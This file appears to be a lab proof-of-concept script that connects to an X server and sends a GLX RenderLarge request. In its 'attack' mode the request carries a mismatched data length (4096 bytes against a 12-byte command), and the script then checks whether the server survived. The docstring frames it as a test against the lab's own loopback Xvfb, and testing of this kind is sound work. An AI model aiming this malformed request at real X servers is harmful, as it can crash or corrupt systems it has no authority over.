#!/usr/bin/env python3
"""Drive a live Xvfb on 127.0.0.1 with the upstream GLX RenderLarge wire test.

Request builders are loaded from pinned upstream pyxtest files at fix commit
2abe4632. No external target is contacted: host/port come from argv and are
expected to be this lab's own loopback listener.
"""
import importlib.util
import select
import socket
import struct
import sys
import time
from pathlib import Path

PINS = Path(__file__).resolve().parent.parent / "pins"


def load(name, path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


glx = load("pin_glx", PINS / "proto-glx-fixed.py")
x11 = load("pin_x11", PINS / "proto-x11-fixed.py")


class Conn:
    def __init__(self, host, port):
        self.sock = socket.create_connection((host, port), 5)
        self.seq = 0
        self.root_window = 0
        self.root_visual = 0
        self._base = 0
        self._next = 1
        self._handshake()

    def _recv(self, n):
        out = b""
        while len(out) < n:
            chunk = self.sock.recv(n - len(out))
            if not chunk:
                raise ConnectionError("server closed connection")
            out += chunk
        return out

    def _handshake(self):
        self.sock.sendall(struct.pack("<BxHHHHxx", 0x6c, 11, 0, 0, 0))
        header = self._recv(8)
        if header[0] != 1:
            raise ConnectionError(f"setup refused status={header[0]}")
        extra_len = struct.unpack_from("<H", header, 6)[0]
        data = self._recv(extra_len * 4)
        _, res_base, res_mask, _, vendor_len, _, n_screens, n_formats = (
            struct.unpack_from("<IIIIHHBB", data, 0)
        )
        self._base = res_base
        self._mask = res_mask
        offset = 32 + ((vendor_len + 3) & ~3) + n_formats * 8
        fields = struct.unpack_from("<IIIIIHHHHHHIBBB", data, offset)
        self.root_window = fields[0]
        self.root_visual = fields[11]
        print(f"SETUP resource_base=0x{res_base:x} mask=0x{res_mask:x} "
              f"root_window=0x{self.root_window:x} root_visual=0x{self.root_visual:x}")

    def alloc_id(self):
        xid = self._base | self._next
        self._next += 1
        return xid

    def send(self, data):
        self.seq += 1
        self.sock.sendall(data)
        return self.seq

    def recv(self, timeout=5.0):
        if not select.select([self.sock], [], [], timeout)[0]:
            return None
        raw = self._recv(32)
        rtype = raw[0]
        extra = struct.unpack_from("<I", raw, 4)[0]
        if rtype == 1 and extra:
            raw += self._recv(extra * 4)
        return rtype, raw

    def request(self, data, label):
        self.send(data)
        r = self.recv()
        if r is None:
            raise ConnectionError(f"no reply to {label}")
        rtype, raw = r
        if rtype == 0:
            raise ConnectionError(f"{label} X11 error code={raw[1]} "
                                  f"resource=0x{struct.unpack_from('<I', raw, 8)[0]:x}")
        return raw

    def query_extension(self, name):
        raw = self.request(x11.QueryExtensionRequest(name=name).to_bytes("<"),
                           f"QueryExtension({name})")
        present, major, event, error = struct.unpack_from("<BBBB", raw, 8)
        print(f"EXTENSION {name} present={present} major={major} "
              f"first_event={event} first_error={error}")
        return major if present else None

    def close(self):
        self.sock.close()


def main():
    host, port, mode = sys.argv[1], int(sys.argv[2]), sys.argv[3]
    c = Conn(host, port)
    opcode = c.query_extension("GLX")
    ctx_id = c.alloc_id()
    # GLX CreateContext has no reply; only an X11Error would arrive.
    c.send(glx.CreateContextRequest(opcode=opcode, context_id=ctx_id,
                                    visual=c.root_visual, screen=0,
                                    share_list=0, is_direct=1).to_bytes("<"))
    pending = c.recv(0.4)
    if pending and pending[0] == 0:
        raise ConnectionError(f"CreateContext X11 error code={pending[1][1]}")
    print(f"CONTEXT id=0x{ctx_id:x}")

    raw = c.request(glx.MakeCurrentRequest(opcode=opcode, drawable=c.root_window,
                                           context_id=ctx_id).to_bytes("<"),
                    "MakeCurrent")
    tag = struct.unpack_from("<I", raw, 8)[0]
    print(f"CURRENT context_tag=0x{tag:x}")

    if mode == "attack":
        data_bytes = 4096
    elif mode == "safe":
        data_bytes = 12
    else:
        raise SystemExit("mode must be attack|safe")
    payload = struct.pack("<II", 12, 1) + b"\x44" * (data_bytes - 8)
    wire = glx.RenderLargeRequest(opcode=opcode, context_tag=tag,
                                  request_number=1, request_total=2,
                                  data_bytes=data_bytes, data=payload).to_bytes("<")
    c.send(wire)
    print(f"SENT RenderLarge dataBytes={data_bytes} cmdlen=12 "
          f"opcode=1 wire_len={len(wire)}")
    time.sleep(1.5)
    c.send(x11.QueryExtensionRequest(name="GLX").to_bytes("<"))
    for _ in range(8):
        try:
            r = c.recv()
        except ConnectionError as e:
            print(f"SERVER_ALIVE=NO ({e})")
            break
        if r is None:
            print("SERVER_ALIVE=NO (no reply)")
            break
        if r[0] == 0:
            print(f"PENDING_X11_ERROR code={r[1][1]} (skipped for liveness)")
            continue
        print("SERVER_ALIVE=YES")
        break
    c.close()


if __name__ == "__main__":
    main()
